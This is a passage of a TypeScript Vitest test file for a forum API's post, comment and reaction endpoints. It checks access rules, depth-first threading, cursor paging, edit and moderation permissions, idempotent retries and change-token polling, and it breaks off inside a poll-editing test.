import { createHash } from "node:crypto";
import type { FastifyInstance } from "fastify";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { buildServer } from "../src/server.ts";
import { contentRepo, reactionsRepo, withData } from "../src/data/index.ts";
import {
  admin,
  closeFactories,
  createGroup,
  createMembership,
  createPost,
  createUser,
  uniq,
  type SeededGroup,
  type SeededUser,
} from "./factories.ts";
import { signIn } from "./groups-factories.ts";

/**
 * THE POST DETAIL AND THE THREAD — spec §2.6 #45/#49/#50/#51/#60
 *
 * The three post-scoped READS, which are the first operations in the surface
 * that are NOT group-prefixed: the group comes from the row, so the content
 * rule is applied inside the handler rather than by the visibility guard.
 * That is the thing most worth pinning here — an unprefixed route is exactly
 * the shape PR #107 leaked through, and the matrix below is the group slice's
 * matrix re-run against a route the guard cannot cover.
 */

let app: FastifyInstance;

let author: SeededUser;
let member: SeededUser;
let moderator: SeededUser;
let stranger: SeededUser;

let publicG: SeededGroup;
let privateG: SeededGroup;

const cookies: Record<string, string> = {};

let postId: number;
let privatePostId: number;
let hiddenPostId: number;
/** c1 > c2 > (c1a, c1b): a thread deep enough for depth-first to differ from by-id. */
let c1: number;
let c1a: number;
let c1b: number;
let c2: number;

const MISSING_ID = 987_654_321;

beforeAll(async () => {
  app = await buildServer();
  await app.ready();

  author = await createUser({ name: "Forfatter" });
  member = await createUser({ name: "Medlem" });
  moderator = await createUser({ name: "Moderator" });
  stranger = await createUser({ name: "Fremmed" });

  publicG = await createGroup({ privacyLevel: "public_group", slug: uniq("aaben") });
  privateG = await createGroup({ privacyLevel: "private_group", slug: uniq("privat") });

  for (const [user, role] of [
    [author, "member"],
    [member, "member"],
    [moderator, "moderator"],
  ] as const) {
    await createMembership(user.id, publicG.id, { role });
  }
  await createMembership(author.id, privateG.id, { role: "member" });

  postId = await createPost({
    groupId: publicG.id,
    authorId: author.id,
    bodyRaw: "Roden af traaden",
  });
  privatePostId = await createPost({
    groupId: privateG.id,
    authorId: author.id,
    bodyRaw: "Privat",
  });
  hiddenPostId = await createPost({
    groupId: publicG.id,
    authorId: author.id,
    bodyRaw: "Skjult",
  });
  await admin`UPDATE posts SET hidden_at = now(), hidden_reason = 'spam' WHERE id = ${hiddenPostId}`;

  // Insertion order is deliberately NOT thread order: c2 is created between
  // c1's two replies, so an id-ordered list and a depth-first one differ.
  c1 = await createPost({
    groupId: publicG.id,
    authorId: member.id,
    bodyRaw: "Foerste kommentar",
    parentId: postId,
  });
  c1a = await createPost({
    groupId: publicG.id,
    authorId: author.id,
    bodyRaw: "Svar paa foerste",
    parentId: c1,
  });
  c2 = await createPost({
    groupId: publicG.id,
    authorId: moderator.id,
    bodyRaw: "Anden kommentar",
    parentId: postId,
  });
  c1b = await createPost({
    groupId: publicG.id,
    authorId: member.id,
    bodyRaw: "Andet svar paa foerste",
    parentId: c1,
  });

  /**
   * `posts.reply_count` is a STORED counter that the write path maintains
   * (`refreshThreadCounters`). These fixtures insert comments directly, so it
   * is recomputed here the same recursive way — a root's count is its whole
   * subtree, not its direct children.
   */
  await admin`
    WITH RECURSIVE thread AS (
      SELECT c.id FROM posts c WHERE c.parent_id = ${postId} AND c.deleted_at IS NULL
      UNION ALL
      SELECT c.id FROM posts c JOIN thread t ON c.parent_id = t.id
       WHERE c.deleted_at IS NULL
    )
    UPDATE posts SET reply_count = (SELECT count(*)::int FROM thread) WHERE id = ${postId}`;

  for (const user of [author, member, moderator, stranger]) {
    cookies[user.id] = await signIn(user.id);
  }
});

afterAll(async () => {
  await app.close();
  await closeFactories();
});

const get = (url: string, user?: SeededUser) =>
  app.inject({
    method: "GET",
    url,
    ...(user ? { headers: { cookie: cookies[user.id]! } } : {}),
  });

describe("GET /api/v1/posts/{id}", () => {
  it("serves the post to a member, with no embedded thread", async () => {
    const res = await get(`/api/v1/posts/${postId}`, member);
    expect(res.statusCode).toBe(200);
    const { data } = res.json();
    expect(data.id).toBe(postId);
    expect(data.group.slug).toBe(String(publicG.id));
    // D9: the thread is its own request. There is no key to turn off.
    expect(data).not.toHaveProperty("comments");
    // The whole subtree: two top-level comments and two replies.
    expect(data.replyCount).toBe(4);
    expect(data.isHidden).toBe(false);
  });

  it("carries bodyMarkdown for the author and withholds it from everyone else", async () => {
    const mine = await get(`/api/v1/posts/${postId}`, author);
    expect(mine.json().data.can.edit).toBe(true);
    expect(mine.json().data.bodyMarkdown).toBe("Roden af traaden");

    const theirs = await get(`/api/v1/posts/${postId}`, member);
    expect(theirs.json().data.can.edit).toBe(false);
    // `null`, not absent — §1.2, an absent optional is null.
    expect(theirs.json().data.bodyMarkdown).toBeNull();
  });

  it("answers a private group's post with the same 404 as a missing one", async () => {
    const denied = await get(`/api/v1/posts/${privatePostId}`, stranger);
    const missing = await get(`/api/v1/posts/${MISSING_ID}`, stranger);
    expect(denied.statusCode).toBe(404);
    expect(missing.statusCode).toBe(404);
    // Byte-identical but for the request id, which is per request by design.
    const strip = (b: string) => b.replace(/"requestId":"[^"]*"/, '"requestId":"*"');
    expect(strip(denied.body)).toBe(strip(missing.body));
  });

  it("hides a hidden post from a stranger and shows it, flagged, to a moderator", async () => {
    expect((await get(`/api/v1/posts/${hiddenPostId}`, member)).statusCode).toBe(404);
    expect((await get(`/api/v1/posts/${hiddenPostId}`)).statusCode).toBe(404);

    const asMod = await get(`/api/v1/posts/${hiddenPostId}`, moderator);
    expect(asMod.statusCode).toBe(200);
    expect(asMod.json().data.isHidden).toBe(true);
    // Already hidden: there is nothing left to hide.
    expect(asMod.json().data.can.hide).toBe(false);
    expect(asMod.json().data.can.unhide).toBe(true);

    // Its author keeps their own affordances on it.
    const asAuthor = await get(`/api/v1/posts/${hiddenPostId}`, author);
    expect(asAuthor.statusCode).toBe(200);
    expect(asAuthor.json().data.can.edit).toBe(true);
  });

  it("serves a public group's post to an anonymous viewer", async () => {
    const res = await get(`/api/v1/posts/${postId}`);
    expect(res.statusCode).toBe(200);
    expect(res.json().data.can.react).toBe(false);
    expect(res.json().data.bodyMarkdown).toBeNull();
  });
});

describe("GET /api/v1/posts/{id}/comments", () => {
  it("is depth-first, so a reply follows what it replies to", async () => {
    const res = await get(`/api/v1/posts/${postId}/comments`, member);
    expect(res.statusCode).toBe(200);
    const { data } = res.json();

    // c1, its two replies, THEN c2 — even though c2's id sits between them.
    expect(data.map((c: { id: number }) => c.id)).toEqual([c1, c1a, c1b, c2]);
    expect(data.map((c: { depth: number }) => c.depth)).toEqual([0, 1, 1, 0]);
    expect(data[0].parentId).toBeNull();
    expect(data[1].parentId).toBe(c1);
    expect(data[0].replyCount).toBe(2);
  });

  it("?depth=1 returns only the direct replies", async () => {
    const res = await get(`/api/v1/posts/${postId}/comments?depth=1`, member);
    expect(res.json().data.map((c: { id: number }) => c.id)).toEqual([c1, c2]);
  });

  it("addresses a comment's own replies at the same operation (#50)", async () => {
    const res = await get(`/api/v1/posts/${c1}/comments`, member);
    expect(res.json().data.map((c: { id: number }) => c.id)).toEqual([c1a, c1b]);
  });

  it("pages depth-first without repeating or skipping", async () => {
    const first = await get(`/api/v1/posts/${postId}/comments?limit=2`, member);
    expect(first.json().data.map((c: { id: number }) => c.id)).toEqual([c1, c1a]);
    expect(first.json().page.hasMore).toBe(true);

    const next = await get(
      `/api/v1/posts/${postId}/comments?limit=2&cursor=${encodeURIComponent(
        first.json().page.nextCursor,
      )}`,
      member,
    );
    expect(next.json().data.map((c: { id: number }) => c.id)).toEqual([c1b, c2]);
    expect(next.json().page.hasMore).toBe(false);
  });

  it("refuses a cursor minted against the other depth (§1.3)", async () => {
    const first = await get(`/api/v1/posts/${postId}/comments?limit=2`, member);
    const res = await get(
      `/api/v1/posts/${postId}/comments?depth=1&limit=2&cursor=${encodeURIComponent(
        first.json().page.nextCursor,
      )}`,
      member,
    );
    expect(res.statusCode).toBe(400);
    expect(res.json().error.code).toBe("cursorMismatch");
  });

  it("carries a can block whose reply matches membership", async () => {
    const asMember = await get(`/api/v1/posts/${postId}/comments`, member);
    const own = asMember.json().data.find((c: { id: number }) => c.id === c1);
    const theirs = asMember.json().data.find((c: { id: number }) => c.id === c2);

    expect(own.can.reply).toBe(true);
    // Their own comment: editable, and not flaggable by them.
    expect(own.can.edit).toBe(true);
    expect(own.can.flag).toBe(false);
    // Somebody else's: flaggable, not editable.
    expect(theirs.can.edit).toBe(false);
    expect(theirs.can.flag).toBe(true);

    const asStranger = await get(`/api/v1/posts/${postId}/comments`, stranger);
    expect(asStranger.json().data[0].can.reply).toBe(false);
    expect(asStranger.json().data[0].can.flag).toBe(false);
  });

  it("answers a private group's thread with a 404 for a stranger", async () => {
    expect(
      (await get(`/api/v1/posts/${privatePostId}/comments`, stranger)).statusCode,
    ).toBe(404);
  });
});

describe("GET /api/v1/posts/{id}/reactions", () => {
  beforeAll(async () => {
    await admin`
      INSERT INTO reactions (post_id, user_id, emoji, created_at) VALUES
        (${postId}, ${member.id},    '👍', now() - interval '2 minutes'),
        (${postId}, ${moderator.id}, '❤️', now() - interval '1 minute')`;
  });

  it("lists reactors oldest first (QR7)", async () => {
    const res = await get(`/api/v1/posts/${postId}/reactions`, member);
    expect(res.statusCode).toBe(200);
    const { data } = res.json();
    expect(data.map((r: { user: { id: number } }) => r.user.id)).toEqual([
      member.id,
      moderator.id,
    ]);
    expect(data[0].emoji).toBe("👍");
    expect(data[0].user.avatar).toHaveProperty("medium");
  });

  it("filters by emoji", async () => {
    const res = await get(`/api/v1/posts/${postId}/reactions?emoji=${encodeURIComponent("❤️")}`, member);
    expect(res.json().data).toHaveLength(1);
    expect(res.json().data[0].user.id).toBe(moderator.id);
  });

  it("404s a post the viewer cannot see", async () => {
    expect(
      (await get(`/api/v1/posts/${privatePostId}/reactions`, stranger)).statusCode,
    ).toBe(404);
  });

  /**
   * OSO-695: WHO REACTED IS A LIST OF PEOPLE, and people are login-only — on a
   * public group's post too. The post, its author and its reaction COUNTS stay
   * readable signed out; the names behind the counts do not.
   */
  it("401s an anonymous caller, even on a public group's post", async () => {
    const res = await get(`/api/v1/posts/${postId}/reactions`);
    expect(res.statusCode).toBe(401);
    expect(res.json().error.code).toBe("unauthenticated");

    const post = await get(`/api/v1/posts/${postId}`);
    expect(post.statusCode).toBe(200);
    expect(post.json().data.reactions.counts.length).toBeGreaterThan(0);
  });

  /**
   * RULING D-B: THIS IS A CURSOR PAGE, AND IT USED TO BE A BARE ARRAY
   * D4 gives every collection one cursor scheme with no exceptions, and names
   * short lists specifically: paging cannot be retrofitted onto a shape a
   * client has already consumed as an array. The reaction sheet on a busy
   * post is not twelve rows.
   */
  it("is cursor-paged, ascending, with no row repeated or dropped (D4/D-B)", async () => {
    const pageOne = await get(`/api/v1/posts/${postId}/reactions?limit=1`, member);
    expect(pageOne.statusCode).toBe(200);
    expect(pageOne.json().data).toHaveLength(1);
    expect(pageOne.json().page.hasMore).toBe(true);
    expect(pageOne.json().data[0].user.id).toBe(member.id);

    const cursor = pageOne.json().page.nextCursor as string;
    const pageTwo = await get(
      `/api/v1/posts/${postId}/reactions?limit=1&cursor=${encodeURIComponent(cursor)}`,
      member,
    );
    expect(pageTwo.json().data.map((r: { user: { id: number } }) => r.user.id)).toEqual([
      moderator.id,
    ]);
    expect(pageTwo.json().page.hasMore).toBe(false);
    expect(pageTwo.json().page.nextCursor).toBeNull();
  });

  it("puts the `?emoji=` filter in the SQL and in the cursor fingerprint", async () => {
    // Filtered in SQL, so `hasMore` describes the FILTERED set rather than
    // the page the filter was applied to afterwards.
    const filtered = await get(
      `/api/v1/posts/${postId}/reactions?limit=1&emoji=${encodeURIComponent("❤️")}`,
      member,
    );
    expect(filtered.json().data).toHaveLength(1);
    expect(filtered.json().page.hasMore).toBe(false);

    const unfiltered = await get(`/api/v1/posts/${postId}/reactions?limit=1`, member);
    const wrong = await get(
      `/api/v1/posts/${postId}/reactions?limit=1&emoji=${encodeURIComponent("❤️")}` +
        `&cursor=${encodeURIComponent(unfiltered.json().page.nextCursor as string)}`,
      member,
    );
    expect(wrong.statusCode).toBe(400);
    expect(wrong.json().error.code).toBe("cursorMismatch");
  });
});

/**
 * The writes — §2.6 #48/#52/#53/#54/#55/#76.
 *
 * Each of these mutates, so each seeds its OWN post rather than sharing the
 * read fixtures: a suite where test three depends on test two having deleted
 * something is a suite that reports the wrong failure.
 */

const CLIENT = { "x-theta-client": "theta-test/1.0" };

const send = (
  method: "POST" | "PUT" | "PATCH" | "DELETE",
  url: string,
  user: SeededUser,
  payload?: Record<string, unknown>,
) =>
  app.inject({
    method,
    url,
    headers: { cookie: cookies[user.id]!, ...CLIENT },
    ...(payload === undefined ? {} : { payload: payload as object }),
  });

async function seedPost(authorId: number, body = "Til redigering") {
  return createPost({ groupId: publicG.id, authorId, bodyRaw: body });
}

/**
 * OSO-485 — `:niels:` IS NOT A SHORTCODE, AND IT USED TO BE ACCEPTED
 * The colons keep the value out of `CUSTOM_SHORTCODE_RE`, so it fell through
 * to the "then it is a literal unicode character" branch of `resolveEmoji`
 * and was stored verbatim — visible only as a broken twemoji image. The form
 * is refused now, and the point of the last assertion is that nothing was
 * written on the way to the refusal.
 */
describe("PUT /api/v1/posts/{id}/reaction — the colon form", () => {
  const COLON_MESSAGE = "Skriv emoji-navnet uden koloner, fx smil i stedet for :smil:";

  it("refuses `:shortcode:` and `:👍:` with a message naming the fix", async () => {
    const id = await seedPost(author.id);
    for (const emoji of [":niels:", ":👍:", "a:b"]) {
      const res = await send("PUT", `/api/v1/posts/${id}/reaction`, member, { emoji });
      expect(res.statusCode, emoji).toBe(422);
      expect(res.json<{ error: { message: string } }>().error.message).toBe(COLON_MESSAGE);
    }
    const rows = await admin`SELECT emoji FROM reactions WHERE post_id = ${id}`;
    expect(rows).toHaveLength(0);
  });

  it("still takes the bare unicode emoji it always took", async () => {
    const id = await seedPost(author.id);
    const res = await send("PUT", `/api/v1/posts/${id}/reaction`, member, { emoji: "👍" });
    expect(res.statusCode).toBe(200);
    expect(res.json().data.reactions.mine).toBe("👍");
  });
});

// the post and its thread are pollable — §1.10 / OSO-489

/**
 * THE TWO FASTEST POLLS ON THE SURFACE, AND THE RULE THEY HAVE TO SATISFY
 * §3.6 asks for a test per pollable read that mutates each rendered element in
 * turn, because the failure mode is a screen that silently stops updating and
 * nothing else notices. These two suites are that test.
 *
 * They are built differently on purpose, and the difference is the point:
 * `GET /posts/{id}` hashes its own document, so completeness is structural and
 * the cases below are a spot check; `GET /posts/{id}/comments` runs a
 * fingerprint query with marks enumerated by hand, so every mark needs a
 * mutation that fires it.
 */
describe("GET /api/v1/posts/{id} — ?ifChanged=", () => {
  let subject: number;

  beforeAll(async () => {
    subject = await createPost({
      groupId: publicG.id,
      authorId: author.id,
      bodyRaw: "Til polling",
    });
  });

  const token = async (): Promise<string> => {
    const res = await get(`/api/v1/posts/${subject}`, member);
    expect(res.statusCode).toBe(200);
    return res.json().meta.state as string;
  };

  it("answers 200 with data: null — never 304 (envelope.ts)", async () => {
    const initial = await token();
    const res = await get(
      `/api/v1/posts/${subject}?ifChanged=${encodeURIComponent(initial)}`,
      member,
    );
    expect(res.statusCode).toBe(200);
    const body = res.json();
    expect(body.data).toBeNull();
    expect(body.meta.unchanged).toBe(true);
    // The token comes back even though it did not change: a client that keeps
    // only the last response still has what the next poll needs.
    expect(body.meta.state).toBe(initial);
    expect(body.meta.pollAfterMs).toBe(5000);
  });

  it("misses on an unrecognised token instead of erroring (§1.10)", async () => {
    const res = await get(`/api/v1/posts/${subject}?ifChanged=st_nonsense`, member);
    expect(res.statusCode).toBe(200);
    expect(res.json().data.id).toBe(subject);
  });

  it("moves the token for each thing the document renders", async () => {
    let previous = await token();
    const moves = async (label: string, mutate: () => Promise<unknown>) => {
      await mutate();
      const next = await token();
      expect(next, `${label} must move the post's state token`).not.toBe(previous);
      previous = next;
    };

    await moves("an edit", () =>
      send("PATCH", `/api/v1/posts/${subject}`, author, { bodyMarkdown: "Rettet" }),
    );
    // `updatedAt` does NOT move for a reaction — the case §1.10 calls out.
    await moves("a reaction", () =>
      send("PUT", `/api/v1/posts/${subject}/reaction`, member, { emoji: "👍" }),
    );
    await moves("a reaction SWAPPED (one row out, one in, count flat)", () =>
      send("PUT", `/api/v1/posts/${subject}/reaction`, member, { emoji: "❤️" }),
    );
    await moves("a reaction removed", () =>
      send("DELETE", `/api/v1/posts/${subject}/reaction`, member),
    );
    // `replyCount` is on the document even though the comments are not.
    await moves("a comment", () =>
      send("POST", `/api/v1/posts/${subject}/comments`, member, {
        bodyMarkdown: "Hej",
      }),
    );
  });
});

describe("GET /api/v1/posts/{id}/comments — ?ifChanged=", () => {
  let root: number;
  let first: number;
  let second: number;

  beforeAll(async () => {
    root = await createPost({
      groupId: publicG.id,
      authorId: author.id,
      bodyRaw: "Traad til polling",
    });
    first = await createPost({
      groupId: publicG.id,
      authorId: member.id,
      bodyRaw: "En",
      parentId: root,
    });
    second = await createPost({
      groupId: publicG.id,
      authorId: member.id,
      bodyRaw: "To",
      parentId: root,
    });
  });

  const token = async (query = ""): Promise<string> => {
    const res = await get(`/api/v1/posts/${root}/comments${query}`, member);
    expect(res.statusCode).toBe(200);
    return res.json().meta.state as string;
  };

  it("answers 200 with data: null and no page block", async () => {
    const initial = await token();
    const res = await get(
      `/api/v1/posts/${root}/comments?ifChanged=${encodeURIComponent(initial)}`,
      member,
    );
    expect(res.statusCode).toBe(200);
    const body = res.json();
    expect(body.data).toBeNull();
    expect(body.meta.unchanged).toBe(true);
    expect(body.meta.state).toBe(initial);
    expect(body.meta.pollAfterMs).toBe(5000);
    expect(body.page).toBeUndefined();
  });

  /**
   * THE TOKEN DESCRIBES THE WHOLE SUBTREE, NOT THE PAGE IT CAME WITH
   * This is the property the client's whole saving rests on. `getAllComments`
   * follows the cursor and sends `ifChanged` on the FIRST page only; if a
   * page-1 token could hit while page 2 had changed, the walk would stop and
   * render a stale thread. So a mutation on a row that page 1 does not even
   * contain must move page 1's token.
   */
  it("moves page 1's token when a row on a LATER page changes", async () => {
    const pageOne = await token("?limit=1");
    const rendered = await get(`/api/v1/posts/${root}/comments?limit=1`, member);
    // The premise: `second` is genuinely not on this page.
    expect(rendered.json().data.map((c: { id: number }) => c.id)).toEqual([first]);

    await send("PUT", `/api/v1/posts/${second}/reaction`, member, { emoji: "👍" });

    expect(await token("?limit=1"), "a later page's reaction must move page 1").not.toBe(
      pageOne,
    );
  });

  it("moves the token for every mark the fingerprint carries", async () => {
    let previous = await token();
    const moves = async (label: string, mutate: () => Promise<unknown>) => {
      await mutate();
      const next = await token();
      expect(next, `${label} must move the thread's state token`).not.toBe(previous);
      previous = next;
    };

    let reply = 0;
    await moves("a new comment", async () => {
      const res = await send("POST", `/api/v1/posts/${root}/comments`, member, {
        bodyMarkdown: "Tre",
      });
      reply = res.json().data.id;
    });
    await moves("a NESTED reply — the walk is recursive", () =>
      send("POST", `/api/v1/posts/${reply}/comments`, author, {
        bodyMarkdown: "Svar",
      }),
    );
    await moves("an edit", () =>
      send("PATCH", `/api/v1/posts/${reply}`, member, { bodyMarkdown: "Rettet" }),
    );
    await moves("a reaction on a comment", () =>
      send("PUT", `/api/v1/posts/${reply}/reaction`, author, { emoji: "👍" }),
    );
    await moves("a reaction SWAPPED", () =>
      send("PUT", `/api/v1/posts/${reply}/reaction`, author, { emoji: "❤️" }),
    );
    await moves("a reaction removed", () =>
      send("DELETE", `/api/v1/posts/${reply}/reaction`, author),
    );
    await moves("a moderator HIDING a comment", () =>
      send("POST", `/api/v1/posts/${reply}/hide`, moderator, { reason: "spam" }),
    );
    /**
     * UNHIDING LOWERS `max(hidden_at)`, so the max alone cannot see it. The
     * paired count is what does, and this is the case it exists for — the
     * hidden comment and its subtree come BACK into a non-moderator's
     * document.
     */
    await moves("...and unhiding it again", async () => {
      await admin`UPDATE posts SET hidden_at = NULL, hidden_reason = NULL
                   WHERE id = ${reply}`;
    });
    await moves("a delete", () =>
      send("DELETE", `/api/v1/posts/${reply}`, member),
    );
  });

  /**
   * TWO VIEWERS OF ONE UNCHANGED THREAD HOLD DIFFERENT DOCUMENTS — a moderator
   * sees hidden comments, flagged rather than removed — so they must not be
   * able to hold each other's token. `canModerate` is hashed into the state
   * for exactly this.
   */
  it("gives a moderator a different token from a plain member", async () => {
    const asMember = await token();
    const res = await get(`/api/v1/posts/${root}/comments`, moderator);
    expect(res.json().meta.state).not.toBe(asMember);
  });
});

describe("PATCH /api/v1/posts/{id}", () => {
  it("lets the author rewrite the body and answers with the post", async () => {
    const id = await seedPost(author.id);
    const res = await send("PATCH", `/api/v1/posts/${id}`, author, {
      bodyMarkdown: "Rettet tekst",
    });
    expect(res.statusCode).toBe(200);
    expect(res.json().data.bodyHtml).toContain("Rettet tekst");
    // The author may edit, so the source travels back with it.
    expect(res.json().data.bodyMarkdown).toBe("Rettet tekst");
    expect(res.json().data.editedAt).not.toBeNull();
  });

  it("leaves an omitted field alone (§1.7)", async () => {
    const id = await seedPost(author.id, "Uroert");
    const res = await send("PATCH", `/api/v1/posts/${id}`, author, {
      title: "En overskrift",
    });
    expect(res.statusCode).toBe(200);
    expect(res.json().data.title).toBe("En overskrift");
    expect(res.json().data.bodyMarkdown).toBe("Uroert");
  });

  it("does not make a post anonymous afterwards: `isAnonymous` is not an edit field", async () => {
    const id = await seedPost(author.id);
    const res = await send("PATCH", `/api/v1/posts/${id}`, author, { isAnonymous: true });
    expect(res.statusCode).toBe(422);
    expect(res.json().error.fields[0].code).toBe("unknownParameter");
    const [row] = await admin<{ is_anonymous: boolean }[]>`SELECT is_anonymous FROM posts WHERE id = ${id}`;
    expect(row!.is_anonymous).toBe(false);
  });

  it("refuses a non-author with 403, not 404 — they can read it (§1.5)", async () => {
    const id = await seedPost(author.id);
    const res = await send("PATCH", `/api/v1/posts/${id}`, member, {
      bodyMarkdown: "Ikke min",
    });
    expect(res.statusCode).toBe(403);
    expect(res.json().error.code).toBe("forbidden");
  });

  it("refuses a moderator too — editing is never a moderator right (#52)", async () => {
    const id = await seedPost(author.id);
    const res = await send("PATCH", `/api/v1/posts/${id}`, moderator, {
      bodyMarkdown: "Modereret",
    });
    expect(res.statusCode).toBe(403);
  });

  it("rejects an edit that empties the post", async () => {
    const id = await seedPost(author.id);
    const res = await send("PATCH", `/api/v1/posts/${id}`, author, {
      bodyMarkdown: "   ",
    });
    expect(res.statusCode).toBe(422);
    expect(res.json().error.code).toBe("bodyEmpty");
  });

  it("rejects an unknown field rather than ignoring it (§1.4)", async () => {
    const id = await seedPost(author.id);
    const res = await send("PATCH", `/api/v1/posts/${id}`, author, {
      bodyMarkdown: "ok",
      cooked: "<p>nope</p>",
    });
    // A BODY failure is 422 `validationFailed`; 400 `badRequest` is the query
    // string's answer. Either way the field is refused, not dropped.
    expect(res.statusCode).toBe(422);
    expect(res.json().error.code).toBe("validationFailed");
  });
});

/**
 * OSO-2331: a body is parsed and rendered when it is written, so its length is
 * capped where it is written, on every route that writes one.
 */
describe("the body length cap", () => {
  it("refuses a post, an edit and a comment over 100,000 characters, by name", async () => {
    const long = "a".repeat(100_001);
    const id = await seedPost(author.id);
    for (const res of [
      await app.inject({
        method: "POST",
        url: `/api/v1/groups/${publicG.slug}/posts`,
        headers: { cookie: cookies[author.id]!, ...CLIENT, "idempotency-key": uniq("lang") },
        payload: { bodyMarkdown: long },
      }),
      await send("PATCH", `/api/v1/posts/${id}`, author, { bodyMarkdown: long }),
      await send("POST", `/api/v1/posts/${postId}/comments`, member, { bodyMarkdown: long }),
    ]) {
      expect(res.statusCode).toBe(422);
      expect(res.json().error.fields[0]).toMatchObject({
        path: "bodyMarkdown",
        message: "Teksten kan højst være 100.000 tegn.",
      });
    }
    const atCap = await send("PATCH", `/api/v1/posts/${id}`, author, { bodyMarkdown: "a".repeat(100_000) });
    expect(atCap.statusCode).toBe(200);
  });
});

describe("DELETE /api/v1/posts/{id}", () => {
  it("answers 204 with no body and makes the post a 404 afterwards", async () => {
    const id = await seedPost(author.id);
    const res = await send("DELETE", `/api/v1/posts/${id}`, author);
    expect(res.statusCode).toBe(204);
    expect(res.body).toBe("");
    expect((await get(`/api/v1/posts/${id}`, author)).statusCode).toBe(404);
  });

  it("lets a moderator delete somebody else's post", async () => {
    const id = await seedPost(author.id);
    expect((await send("DELETE", `/api/v1/posts/${id}`, moderator)).statusCode).toBe(204);
  });

  it("refuses a plain member", async () => {
    const id = await seedPost(author.id);
    const res = await send("DELETE", `/api/v1/posts/${id}`, member);
    expect(res.statusCode).toBe(403);
  });
});

describe("POST /api/v1/posts/{id}/hide and /unhide", () => {
  it("hides for a moderator and answers with the post, flagged", async () => {
    const id = await seedPost(author.id);
    const res = await send("POST", `/api/v1/posts/${id}/hide`, moderator, {
      reason: "spam",
    });
    expect(res.statusCode).toBe(200);
    expect(res.json().data.isHidden).toBe(true);
    // Now hidden, so there is nothing left to hide — only to show again.
    expect(res.json().data.can.hide).toBe(false);
    expect(res.json().data.can.unhide).toBe(true);

    // And it has left everyone else's view.
    expect((await get(`/api/v1/posts/${id}`, member)).statusCode).toBe(404);

    const back = await send("POST", `/api/v1/posts/${id}/unhide`, moderator, {});
    expect(back.statusCode).toBe(200);
    expect(back.json().data.isHidden).toBe(false);
    expect(back.json().data.can.unhide).toBe(false);
    expect(back.json().data.can.hide).toBe(true);
    expect((await get(`/api/v1/posts/${id}`, member)).statusCode).toBe(200);

    // The other direction of D11: `can.unhide: false` is a 409 at the route.
    const again = await send("POST", `/api/v1/posts/${id}/unhide`, moderator, {});
    expect(again.statusCode).toBe(409);
  });

  it("refuses a member", async () => {
    const id = await seedPost(author.id);
    const res = await send("POST", `/api/v1/posts/${id}/hide`, member, {});
    expect(res.statusCode).toBe(403);
  });
});

describe("POST /api/v1/posts/{id}/comments", () => {
  it("comments on a root post — the parent is the URL", async () => {
    const id = await seedPost(author.id, "Rod");
    const res = await send("POST", `/api/v1/posts/${id}/comments`, member, {
      bodyMarkdown: "En kommentar",
    });
    expect(res.statusCode).toBe(201);
    expect(res.headers.location).toBe(`/api/v1/posts/${res.json().data.id}`);
    const comment = res.json().data;
    expect(comment.bodyHtml).toContain("En kommentar");
    expect(comment.depth).toBe(0);
    // Top of what was asked for, so null rather than the root's id.
    expect(comment.parentId).toBeNull();
    expect(comment.can.reply).toBe(true);

    // It is in the thread, at depth 0.
    const thread = await get(`/api/v1/posts/${id}/comments`, member);
    expect(thread.json().data.map((c: { id: number }) => c.id)).toEqual([comment.id]);
  });

  it("replies by addressing the comment, with no post number anywhere (C4)", async () => {
    const id = await seedPost(author.id, "Rod");
    const first = await send("POST", `/api/v1/posts/${id}/comments`, member, {
      bodyMarkdown: "Foerste",
    });
    const reply = await send(
      "POST",
      `/api/v1/posts/${first.json().data.id}/comments`,
      moderator,
      { bodyMarkdown: "Svar" },
    );
    expect(reply.statusCode).toBe(201);

    const thread = await get(`/api/v1/posts/${id}/comments`, member);
    const rows = thread.json().data;
    expect(rows.map((c: { depth: number }) => c.depth)).toEqual([0, 1]);
    expect(rows[1].parentId).toBe(first.json().data.id);
  });

  it("bumps the root's reply count", async () => {
    const id = await seedPost(author.id, "Rod");
    await send("POST", `/api/v1/posts/${id}/comments`, member, {
      bodyMarkdown: "En",
    });
    expect((await get(`/api/v1/posts/${id}`, member)).json().data.replyCount).toBe(1);
  });

  it("refuses a non-member of a public group (ruling 4)", async () => {
    const id = await seedPost(author.id, "Rod");
    const res = await send("POST", `/api/v1/posts/${id}/comments`, stranger, {
      bodyMarkdown: "Udefra",
    });
    expect(res.statusCode).toBe(403);
    expect(res.json().error.code).toBe("membershipRequired");
  });

  it("rejects an empty comment", async () => {
    const id = await seedPost(author.id, "Rod");
    const res = await send("POST", `/api/v1/posts/${id}/comments`, member, {
      bodyMarkdown: "",
    });
    expect(res.statusCode).toBe(422);
    expect(res.json().error.code).toBe("bodyEmpty");
  });

  it("refuses anonymity in a group that does not allow it", async () => {
    const id = await seedPost(author.id, "Rod");
    const res = await send("POST", `/api/v1/posts/${id}/comments`, member, {
      bodyMarkdown: "Anonym",
      isAnonymous: true,
    });
    expect(res.statusCode).toBe(422);
    expect(res.json().error.code).toBe("anonymousNotAllowed");
  });

  it("replays a retry under the same Idempotency-Key instead of commenting twice (OSO-916)", async () => {
    const id = await seedPost(author.id, "Rod");
    const comment = (key: string) =>
      app.inject({
        method: "POST",
        url: `/api/v1/posts/${id}/comments`,
        headers: { cookie: cookies[member.id]!, ...CLIENT, "idempotency-key": key },
        payload: { bodyMarkdown: "Gentaget" },
      });

    const first = await comment("oso-916-key-a");
    const again = await comment("oso-916-key-a");
    expect(first.statusCode).toBe(201);
    expect(again.statusCode).toBe(201);
    expect(again.json().data).toEqual(first.json().data);
    expect(again.json().meta.idempotentReplay).toBe(true);
    expect(again.headers.location).toBe(first.headers.location);

    const thread = async () => (await get(`/api/v1/posts/${id}/comments`, member)).json().data;
    expect(await thread()).toHaveLength(1);
    // The publish effects ran once too: the counter moved by one.
    expect((await get(`/api/v1/posts/${id}`, member)).json().data.replyCount).toBe(1);

    // A different key is a different comment; no key still works.
    expect((await comment("oso-916-key-b")).statusCode).toBe(201);
    expect((await send("POST", `/api/v1/posts/${id}/comments`, member, { bodyMarkdown: "Uden" })).statusCode).toBe(201);
    expect(await thread()).toHaveLength(3);
  });
});

describe("PATCH /api/v1/posts/{id} — `polls` in the contract (§1.12)", () => {
  const pollRows = (id: number) =>
    admin<{ name: string; digest: string }[]>`
      SELECT p.name, o.digest FROM polls p
        JOIN poll_options o ON o.poll_id = p.id
       WHERE p.post_id = ${id}
       ORDER BY p.id, o.position`;

  it("adds a poll as ROWS, and the read side renders it", async () => {
    const id = await seedPost(author.id, "Uden afstemning endnu");
    const res = await send("PATCH", `/api/v1/posts/${id}`, author, {
